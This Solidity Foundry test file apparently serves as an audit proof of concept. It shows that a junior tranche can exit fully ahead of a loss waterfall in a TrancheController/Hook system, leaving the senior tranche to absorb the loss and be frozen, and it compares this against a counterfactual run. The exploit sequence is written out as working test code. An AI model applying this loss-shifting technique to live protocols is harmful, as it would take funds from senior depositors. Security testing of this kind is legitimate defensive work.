// SPDX-License-Identifier: MIT
pragma solidity ^0.8.18;

import "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {Hook} from "../../src/Hook.sol";
import {TrancheController} from "../../src/TrancheController.sol";

contract MockAsset is ERC20 {
    constructor() ERC20("Mock Asset", "MA") {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }

    function burn(address from, uint256 amount) external {
        _burn(from, amount);
    }
}

contract MockAuthorizer {
    function isAuthorized(bytes32, address) external pure returns (bool) {
        return true;
    }
}

contract MockVault {
    MockAsset public immutable assetToken;
    mapping(address => uint256) public balanceOf;
    uint256 public totalSupply;

    constructor(MockAsset asset_) {
        assetToken = asset_;
    }

    function deposit(uint256 assets, address receiver) external returns (uint256 shares) {
        uint256 supply = totalSupply;
        uint256 assetsBefore = assetToken.balanceOf(address(this));
        shares = supply == 0 ? assets : (assets * supply) / assetsBefore;
        require(shares > 0, "zero shares");

        assetToken.transferFrom(msg.sender, address(this), assets);
        balanceOf[receiver] += shares;
        totalSupply = supply + shares;
    }

    function maxRedeem(address owner) external view returns (uint256) {
        return balanceOf[owner];
    }

    function previewWithdraw(uint256 assets) external view returns (uint256) {
        return _divUp(assets * totalSupply, assetToken.balanceOf(address(this)));
    }

    function convertToAssets(uint256 shares) public view returns (uint256) {
        uint256 supply = totalSupply;
        if (supply == 0) return shares;
        return (shares * assetToken.balanceOf(address(this))) / supply;
    }

    function redeem(uint256 shares, address receiver, address owner) external returns (uint256 assets) {
        require(balanceOf[owner] >= shares, "shares");

        uint256 supply = totalSupply;
        assets = (shares * assetToken.balanceOf(address(this))) / supply;

        balanceOf[owner] -= shares;
        totalSupply = supply - shares;
        assetToken.transfer(receiver, assets);
    }

    function _divUp(uint256 a, uint256 b) internal pure returns (uint256) {
        return a == 0 ? 0 : ((a - 1) / b) + 1;
    }
}

contract MockTranche {
    MockAsset public immutable asset;
    TrancheController public immutable controller;

    constructor(MockAsset asset_, TrancheController controller_) {
        asset = asset_;
        controller = controller_;
    }

    function deposit(uint256 amount) external {
        asset.approve(address(controller), amount);
        controller.depositFromTranche(amount);
    }

    function withdraw(uint256 amount) external {
        controller.withdrawFromTranche(amount);
    }
}

contract Test_HS_AE_001 is Test {
    uint256 internal constant WAD = 1e18;

    struct SystemState {
        MockAsset asset;
        MockVault vault;
        TrancheController controller;
        Hook hook;
        MockTranche senior;
        MockTranche junior;
    }

    function test_exploit_HS_AE_001() public {
        SystemState memory attacked = _deploySystem();

        attacked.asset.burn(address(attacked.vault), 50 * WAD);

        (uint256 juniorClaim, uint256 juniorCovered) = attacked.controller.trancheCoverage(address(attacked.junior));
        assertEq(juniorClaim, 100 * WAD, "junior claim before exit");
        assertEq(juniorCovered, 50 * WAD, "junior should only be covered for residual backing");

        attacked.hook.setWithdrawRateLimit(address(attacked.junior), uint128(100 * WAD));
        assertGe(attacked.hook.withdrawCap(address(attacked.junior)), 100 * WAD, "hook allows full junior exit");

        attacked.junior.withdraw(100 * WAD);
        attacked.controller.settle();

        assertEq(_baseline(attacked.controller, address(attacked.junior)), 0, "junior exited before waterfall");
        assertEq(_baseline(attacked.controller, address(attacked.senior)), 50 * WAD, "senior absorbs shifted loss");
        assertTrue(_frozen(attacked.controller, address(attacked.senior)), "senior frozen by shifted loss");

        SystemState memory counterfactual = _deploySystem();
        counterfactual.asset.burn(address(counterfactual.vault), 50 * WAD);
        counterfactual.controller.settle();

        assertEq(_baseline(counterfactual.controller, address(counterfactual.senior)), 100 * WAD, "senior protected without exit");
        assertEq(_baseline(counterfactual.controller, address(counterfactual.junior)), 50 * WAD, "junior absorbs loss first");
        assertTrue(_frozen(counterfactual.controller, address(counterfactual.junior)), "junior frozen by intended loss");
    }

    function _deploySystem() internal returns (SystemState memory state) {
        state.asset = new MockAsset();
        MockAuthorizer authorizer = new MockAuthorizer();
        state.vault = new MockVault(state.asset);
        state.controller = new TrancheController(address(state.asset), address(state.vault), address(authorizer));
        state.hook = new Hook(address(authorizer), address(state.controller));

        state.senior = new MockTranche(state.asset, state.controller);
        state.junior = new MockTranche(state.asset, state.controller);

        state.controller.registerTranche(address(state.senior), 0, 0);
        state.controller.registerTranche(address(state.junior), 0, 0);

        state.asset.mint(address(state.senior), 100 * WAD);
        state.asset.mint(address(state.junior), 100 * WAD);
        state.senior.deposit(100 * WAD);
        state.junior.deposit(100 * WAD);
    }

    function _baseline(TrancheController controller, address tranche) internal view returns (uint256 baselineAssets) {
        (,,,, baselineAssets,,) = controller.tranches(tranche);
    }

    function _frozen(TrancheController controller, address tranche) internal view returns (bool frozen) {
        (, frozen,,,,,) = controller.tranches(tranche);
    }
}
